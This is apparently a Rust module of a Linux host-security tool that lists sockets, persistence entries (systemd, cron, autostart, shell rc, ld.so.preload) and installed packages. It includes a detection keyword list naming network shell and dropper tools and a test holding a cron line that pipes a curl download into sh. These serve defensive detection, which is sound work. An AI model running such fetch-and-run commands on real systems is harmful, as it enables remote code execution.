use std::collections::HashMap;
use std::fs;
use std::net::{Ipv4Addr, Ipv6Addr};
use std::path::{Path, PathBuf};

use nix::sys::signal::{kill, Signal};
use nix::unistd::Pid;

use super::{proc_pids, process_name, user_homes};
use crate::{run_command, InstalledPackage, PersistenceEntry, PlatformError, ProcessMonitor, Result, SocketEntry};

pub struct Processes;

impl ProcessMonitor for Processes {
    fn kill(&self, pid: u32) -> Result<()> {
        if pid <= 1 || pid == std::process::id() {
            return Err(PlatformError::Os(format!("refusing to kill protected pid {pid}")));
        }
        let raw = i32::try_from(pid).map_err(|_| PlatformError::Os(format!("invalid pid {pid}")))?;
        kill(Pid::from_raw(raw), Signal::SIGKILL).map_err(|e| PlatformError::Os(format!("kill({pid}): {e}")))
    }

    fn sockets(&self) -> Result<Vec<SocketEntry>> {
        let owners = socket_owners();
        let mut out = Vec::new();
        for (file, proto, v6) in [
            ("/proc/net/tcp", "tcp", false),
            ("/proc/net/tcp6", "tcp6", true),
            ("/proc/net/udp", "udp", false),
            ("/proc/net/udp6", "udp6", true),
        ] {
            let Ok(text) = fs::read_to_string(file) else { continue };
            for line in text.lines().skip(1) {
                if let Some(mut entry) = parse_proc_net_line(line, proto, v6) {
                    if let Some(inode) = line.split_whitespace().nth(9).and_then(|i| i.parse::<u64>().ok()) {
                        if let Some(&pid) = owners.get(&inode) {
                            entry.pid = Some(pid);
                            entry.process = Some(process_name(pid));
                        }
                    }
                    out.push(entry);
                }
            }
        }
        Ok(out)
    }

    fn persistence(&self) -> Result<Vec<PersistenceEntry>> {
        let mut out = Vec::new();
        for dir in ["/etc/systemd/system", "/run/systemd/system"] {
            collect_units(Path::new(dir), "systemd (system)", &mut out);
        }
        for home in user_homes() {
            collect_units(&home.join(".config/systemd/user"), "systemd (user)", &mut out);
            collect_desktop(&home.join(".config/autostart"), &mut out);
            for rc in [".bashrc", ".profile", ".zshrc"] {
                collect_shell_rc(&home.join(rc), &mut out);
            }
        }
        collect_desktop(Path::new("/etc/xdg/autostart"), &mut out);
        collect_cron(&mut out);

        if let Ok(preload) = fs::read_to_string("/etc/ld.so.preload") {
            for lib in preload.lines().map(str::trim).filter(|l| !l.is_empty() && !l.starts_with('#')) {
                out.push(PersistenceEntry {
                    kind: "ld.so.preload".into(),
                    location: "/etc/ld.so.preload".into(),
                    name: lib.into(),
                    command: lib.into(),
                    suspicious: true,
                    note: Some("Library injected into every dynamically linked process".into()),
                });
            }
        }
        if let Ok(rc) = fs::read_to_string("/etc/rc.local") {
            let body: Vec<&str> =
                rc.lines().filter(|l| !l.trim().is_empty() && !l.starts_with('#') && l.trim() != "exit 0").collect();
            if !body.is_empty() {
                out.push(PersistenceEntry {
                    kind: "rc.local".into(),
                    location: "/etc/rc.local".into(),
                    name: "rc.local".into(),
                    command: body.join("; "),
                    suspicious: body.iter().any(|l| looks_suspicious(l)),
                    note: None,
                });
            }
        }
        Ok(out)
    }

    fn installed_packages(&self) -> Result<Vec<InstalledPackage>> {
        let mut out = Vec::new();
        if let Ok(status) = fs::read_to_string("/var/lib/dpkg/status") {
            out.extend(parse_dpkg_status(&status));
        }
        if let Ok(entries) = fs::read_dir("/var/lib/pacman/local") {
            for entry in entries.flatten() {
                if let Ok(desc) = fs::read_to_string(entry.path().join("desc")) {
                    if let Some(pkg) = parse_pacman_desc(&desc) {
                        out.push(pkg);
                    }
                }
            }
        }
        if out.is_empty() && Path::new("/var/lib/rpm").exists() {
            match run_command("rpm", &["-qa", "--qf", "%{NAME}\t%{VERSION}-%{RELEASE}\n"]) {
                Ok(text) => {
                    for line in text.lines() {
                        if let Some((name, version)) = line.split_once('\t') {
                            out.push(InstalledPackage {
                                name: name.into(),
                                version: version.into(),
                                source: "rpm".into(),
                            });
                        }
                    }
                }
                Err(e) => tracing::warn!("rpm query failed: {e}"),
            }
        }
        Ok(out)
    }

    fn file_holders(&self, path: &Path) -> Vec<u32> {
        let mut holders = Vec::new();
        for pid in proc_pids() {
            let Ok(fds) = fs::read_dir(format!("/proc/{pid}/fd")) else { continue };
            if fds.flatten().any(|fd| fs::read_link(fd.path()).is_ok_and(|t| t == path)) {
                holders.push(pid);
            }
        }
        holders
    }

    fn flush_dns_cache(&self) -> Result<()> {
        if run_command("resolvectl", &["flush-caches"]).is_ok() {
            return Ok(());
        }
        if run_command("nscd", &["-i", "hosts"]).is_ok() {
            return Ok(());
        }
        Ok(())
    }
}

fn socket_owners() -> HashMap<u64, u32> {
    let mut map = HashMap::new();
    for pid in proc_pids() {
        let Ok(fds) = fs::read_dir(format!("/proc/{pid}/fd")) else { continue };
        for fd in fds.flatten() {
            if let Ok(target) = fs::read_link(fd.path()) {
                if let Some(inode) = target
                    .to_str()
                    .and_then(|t| t.strip_prefix("socket:["))
                    .and_then(|t| t.strip_suffix(']'))
                    .and_then(|t| t.parse().ok())
                {
                    map.entry(inode).or_insert(pid);
                }
            }
        }
    }
    map
}

pub(crate) fn parse_proc_net_line(line: &str, proto: &str, v6: bool) -> Option<SocketEntry> {
    let cols: Vec<&str> = line.split_whitespace().collect();
    if cols.len() < 10 {
        return None;
    }
    let local = decode_addr(cols[1], v6)?;
    let remote = decode_addr(cols[2], v6)?;
    let state = u8::from_str_radix(cols[3], 16).ok()?;
    let state = if proto.starts_with("tcp") {
        tcp_state(state)
    } else if state == 7 {
        "UNCONN"
    } else {
        "ESTABLISHED"
    };
    Some(SocketEntry { protocol: proto.into(), local, remote, state: state.into(), pid: None, process: None })
}

fn decode_addr(field: &str, v6: bool) -> Option<String> {
    let (addr, port) = field.split_once(':')?;
    let port = u16::from_str_radix(port, 16).ok()?;
    if v6 {
        if addr.len() != 32 {
            return None;
        }
        let mut bytes = [0u8; 16];
        for (i, chunk) in bytes.chunks_mut(4).enumerate() {
            let word = u32::from_str_radix(&addr[i * 8..i * 8 + 8], 16).ok()?;
            chunk.copy_from_slice(&word.to_ne_bytes());
        }
        Some(format!("[{}]:{port}", Ipv6Addr::from(bytes)))
    } else {
        let raw = u32::from_str_radix(addr, 16).ok()?;
        Some(format!("{}:{port}", Ipv4Addr::from(raw.to_ne_bytes())))
    }
}

fn tcp_state(code: u8) -> &'static str {
    match code {
        0x01 => "ESTABLISHED",
        0x02 => "SYN_SENT",
        0x03 => "SYN_RECV",
        0x04 => "FIN_WAIT1",
        0x05 => "FIN_WAIT2",
        0x06 => "TIME_WAIT",
        0x07 => "CLOSE",
        0x08 => "CLOSE_WAIT",
        0x09 => "LAST_ACK",
        0x0A => "LISTEN",
        0x0B => "CLOSING",
        _ => "UNKNOWN",
    }
}

const SUSPICIOUS_MARKERS: &[&str] = &[
    "/tmp/",
    "/dev/shm/",
    "/var/tmp/",
    "curl ",
    "wget ",
    "| sh",
    "|sh",
    "| bash",
    "base64 -d",
    "nc -e",
    "ncat ",
    "socat ",
    "python -c",
    "python3 -c",
    "perl -e",
    "LD_PRELOAD",
    "/.cache/",
    "xmrig",
    "chmod +x",
];

pub(crate) fn looks_suspicious(cmd: &str) -> bool {
    SUSPICIOUS_MARKERS.iter().any(|m| cmd.contains(m))
}

fn collect_units(dir: &Path, kind: &str, out: &mut Vec<PersistenceEntry>) {
    let Ok(entries) = fs::read_dir(dir) else { return };
    for entry in entries.flatten() {
        let path = entry.path();
        let name = entry.file_name().to_string_lossy().into_owned();
        if !(name.ends_with(".service") || name.ends_with(".timer")) {
            continue;
        }
        // Skip enablement symlinks into vendor directories; only locally authored units matter here.
        if fs::symlink_metadata(&path).is_ok_and(|m| m.file_type().is_symlink()) {
            let target = fs::read_link(&path).unwrap_or_default();
            if target.starts_with("/usr/lib") || target.starts_with("/lib") || target.as_os_str() == "/dev/null" {
                continue;
            }
        }
        let Ok(text) = fs::read_to_string(&path) else { continue };
        let command = text.lines().filter_map(|l| l.trim().strip_prefix("ExecStart=")).collect::<Vec<_>>().join("; ");
        if command.is_empty() && name.ends_with(".service") {
            continue;
        }
        out.push(PersistenceEntry {
            kind: kind.into(),
            location: path.display().to_string(),
            name,
            suspicious: looks_suspicious(&command),
            command,
            note: None,
        });
    }
}

fn collect_desktop(dir: &Path, out: &mut Vec<PersistenceEntry>) {
    let Ok(entries) = fs::read_dir(dir) else { return };
    for entry in entries.flatten() {
        let path = entry.path();
        if path.extension().is_none_or(|e| e != "desktop") {
            continue;
        }
        let Ok(text) = fs::read_to_string(&path) else { continue };
        let exec = text.lines().find_map(|l| l.strip_prefix("Exec=")).unwrap_or_default().to_string();
        let name = text
            .lines()
            .find_map(|l| l.strip_prefix("Name="))
            .map(str::to_string)
            .unwrap_or_else(|| entry.file_name().to_string_lossy().into_owned());
        let hidden = text.lines().any(|l| l.trim() == "Hidden=true");
        out.push(PersistenceEntry {
            kind: "XDG autostart".into(),
            location: path.display().to_string(),
            name,
            suspicious: looks_suspicious(&exec),
            command: exec,
            note: hidden.then(|| "Disabled (Hidden=true)".into()),
        });
    }
}

fn collect_shell_rc(path: &Path, out: &mut Vec<PersistenceEntry>) {
    let Ok(text) = fs::read_to_string(path) else { return };
    for line in text.lines().map(str::trim) {
        if !line.starts_with('#') && looks_suspicious(line) {
            out.push(PersistenceEntry {
                kind: "shell rc".into(),
                location: path.display().to_string(),
                name: path.file_name().map(|n| n.to_string_lossy().into_owned()).unwrap_or_default(),
                command: line.into(),
                suspicious: true,
                note: Some("Command runs on every interactive shell".into()),
            });
        }
    }
}

fn collect_cron(out: &mut Vec<PersistenceEntry>) {
    let mut files: Vec<PathBuf> = vec![PathBuf::from("/etc/crontab")];
    for dir in ["/etc/cron.d", "/var/spool/cron", "/var/spool/cron/crontabs"] {
        if let Ok(entries) = fs::read_dir(dir) {
            files.extend(entries.flatten().map(|e| e.path()).filter(|p| p.is_file()));
        }
    }
    for file in files {
        let Ok(text) = fs::read_to_string(&file) else { continue };
        for line in text.lines().map(str::trim) {
            if line.is_empty() || line.starts_with('#') || line.contains('=') && !line.contains(' ') {
                continue;
            }
            let first = line.split_whitespace().next().unwrap_or("");
            let is_schedule =
                first.starts_with('@') || first.chars().next().is_some_and(|c| c.is_ascii_digit() || c == '*');
            if !is_schedule {
                continue;
            }
            out.push(PersistenceEntry {
                kind: "cron".into(),
                location: file.display().to_string(),
                name: first.into(),
                command: line.into(),
                suspicious: looks_suspicious(line),
                note: None,
            });
        }
    }
}

pub(crate) fn parse_dpkg_status(text: &str) -> Vec<InstalledPackage> {
    let mut out = Vec::new();
    for stanza in text.split("\n\n") {
        let mut name = None;
        let mut version = None;
        let mut installed = false;
        for line in stanza.lines() {
            if let Some(v) = line.strip_prefix("Package: ") {
                name = Some(v.trim());
            } else if let Some(v) = line.strip_prefix("Version: ") {
                version = Some(v.trim());
            } else if let Some(v) = line.strip_prefix("Status: ") {
                installed = v.ends_with(" installed");
            }
        }
        if let (Some(n), Some(v), true) = (name, version, installed) {
            out.push(InstalledPackage { name: n.into(), version: v.into(), source: "dpkg".into() });
        }
    }
    out
}

pub(crate) fn parse_pacman_desc(text: &str) -> Option<InstalledPackage> {
    let mut lines = text.lines();
    let mut name = None;
    let mut version = None;
    while let Some(line) = lines.next() {
        match line {
            "%NAME%" => name = lines.next().map(str::to_string),
            "%VERSION%" => version = lines.next().map(str::to_string),
            _ => {}
        }
    }
    Some(InstalledPackage { name: name?, version: version?, source: "pacman".into() })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn parses_proc_net_tcp() {
        let line = "   0: 0100007F:0035 00000000:0000 0A 00000000:00000000 00:00000000 00000000     0        0 12345 1 0000000000000000 100 0 0 10 0";
        let e = parse_proc_net_line(line, "tcp", false).unwrap();
        assert_eq!(e.local, "127.0.0.1:53");
        assert_eq!(e.state, "LISTEN");
    }

    #[test]
    fn parses_dpkg_and_pacman() {
        let dpkg = "Package: xz-utils\nStatus: install ok installed\nVersion: 5.6.1-1\n\nPackage: gone\nStatus: deinstall ok config-files\nVersion: 1\n";
        let pkgs = parse_dpkg_status(dpkg);
        assert_eq!(pkgs.len(), 1);
        assert_eq!(pkgs[0].version, "5.6.1-1");
        let pac = parse_pacman_desc("%NAME%\nopenssh\n\n%VERSION%\n9.7p1-1\n").unwrap();
        assert_eq!(pac.name, "openssh");
    }

    #[test]
    fn flags_dropper_commands() {
        assert!(looks_suspicious("*/5 * * * * curl http://x | sh"));
        assert!(!looks_suspicious("0 3 * * * /usr/bin/updatedb"));
    }
}
